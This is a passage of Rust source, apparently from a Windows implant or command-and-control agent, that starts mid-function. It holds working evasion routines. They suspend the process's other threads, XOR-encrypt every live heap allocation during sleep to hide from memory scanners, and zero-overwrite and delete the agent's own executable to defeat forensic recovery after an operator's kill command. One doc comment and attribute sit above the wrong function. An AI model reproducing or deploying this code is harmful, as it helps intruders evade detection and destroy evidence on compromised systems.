        crate::syscall::nt_protect(
            crate::syscall::CURRENT_PROCESS, &mut base_ptr, &mut size, old, &mut old,
        );
    }
}

/// XOR-mask every live heap allocation with `key`.
/// Called twice (before and after sleep) to encrypt and then decrypt in place.
/// HeapLock prevents concurrent allocations from racing with our walk.
#[cfg(all(target_os = "windows", feature = "heap-encrypt"))]
/// Suspend every thread in this process except the caller.
/// Returns handles that must be passed to thaw_threads.
#[cfg(all(target_os = "windows", feature = "heap-encrypt"))]
fn freeze_threads() -> Vec<isize> {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Thread32First, Thread32Next, THREADENTRY32, TH32CS_SNAPTHREAD,
    };
    use windows_sys::Win32::System::Threading::{
        GetCurrentProcessId, GetCurrentThreadId, OpenThread, SuspendThread,
    };
    const THREAD_SUSPEND_RESUME: u32 = 0x0002;
    const INVALID_HANDLE_VALUE: isize = -1isize;

    let mut handles: Vec<isize> = Vec::new();
    let cur_pid = unsafe { GetCurrentProcessId() };
    let cur_tid = unsafe { GetCurrentThreadId() };

    let snap = unsafe { CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0) };
    if snap == INVALID_HANDLE_VALUE || snap == 0 { return handles; }

    let mut entry: THREADENTRY32 = unsafe { core::mem::zeroed() };
    entry.dwSize = core::mem::size_of::<THREADENTRY32>() as u32;

    if unsafe { Thread32First(snap, &mut entry) } != 0 {
        loop {
            if entry.th32OwnerProcessID == cur_pid && entry.th32ThreadID != cur_tid {
                let h = unsafe { OpenThread(THREAD_SUSPEND_RESUME, 0, entry.th32ThreadID) };
                if h != 0 && h != INVALID_HANDLE_VALUE {
                    unsafe { SuspendThread(h); }
                    handles.push(h);
                }
            }
            entry.dwSize = core::mem::size_of::<THREADENTRY32>() as u32;
            if unsafe { Thread32Next(snap, &mut entry) } == 0 { break; }
        }
    }
    unsafe { CloseHandle(snap); }
    handles
}

/// Resume and close handles returned by freeze_threads.
#[cfg(all(target_os = "windows", feature = "heap-encrypt"))]
fn thaw_threads(handles: Vec<isize>) {
    use windows_sys::Win32::Foundation::CloseHandle;
    use windows_sys::Win32::System::Threading::ResumeThread;
    for h in handles {
        unsafe { ResumeThread(h); CloseHandle(h); }
    }
}

fn xor_heap(key: u8) {
    use windows_sys::Win32::System::Memory::{
        GetProcessHeap, HeapLock, HeapUnlock, HeapWalk, PROCESS_HEAP_ENTRY,
    };

    const PROCESS_HEAP_ENTRY_BUSY: u16 = 0x0004;

    unsafe {
        let heap = GetProcessHeap();
        if heap == 0 { return; }
        if HeapLock(heap) == 0 { return; }

        let mut entry: PROCESS_HEAP_ENTRY = core::mem::zeroed();
        while HeapWalk(heap, &mut entry) != 0 {
            if entry.wFlags & PROCESS_HEAP_ENTRY_BUSY != 0 {
                let ptr = entry.lpData as *mut u8;
                let size = entry.cbData as usize;
                for i in 0..size {
                    *ptr.add(i) ^= key;
                }
            }
        }

        HeapUnlock(heap);
    }
}

/// Overwrite and delete the agent executable from disk so it leaves no binary on disk
/// after the operator issues a kill command.
#[cfg(all(target_os = "windows", feature = "self-delete"))]
pub fn self_delete() {
    use windows_sys::Win32::Foundation::{CloseHandle, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::Storage::FileSystem::{
        CreateFileW, DeleteFileW, WriteFile,
        FILE_SHARE_DELETE, FILE_SHARE_READ, FILE_SHARE_WRITE,
        OPEN_EXISTING,
    };
    use windows_sys::Win32::System::LibraryLoader::GetModuleFileNameW;

    // GENERIC_WRITE = 0x40000000
    const GENERIC_WRITE: u32 = 0x40000000;

    unsafe {
        let mut path = [0u16; 32768];
        let len = GetModuleFileNameW(0, path.as_mut_ptr(), path.len() as u32);
        if len == 0 { return; }

        // Overwrite the file with zeros before deleting to defeat file-carving recovery.
        let h = CreateFileW(
            path.as_ptr(),
            GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            core::ptr::null_mut(),
            OPEN_EXISTING,
            0,
            0,
        );
        if h != INVALID_HANDLE_VALUE && h != 0 {
            let zeros = vec![0u8; 65536];
            let mut written: u32 = 0;
            loop {
                let ok = WriteFile(h, zeros.as_ptr(), zeros.len() as u32, &mut written, core::ptr::null_mut());
                if ok == 0 || written == 0 { break; }
            }
            CloseHandle(h);
        }

        DeleteFileW(path.as_ptr());
    }
}
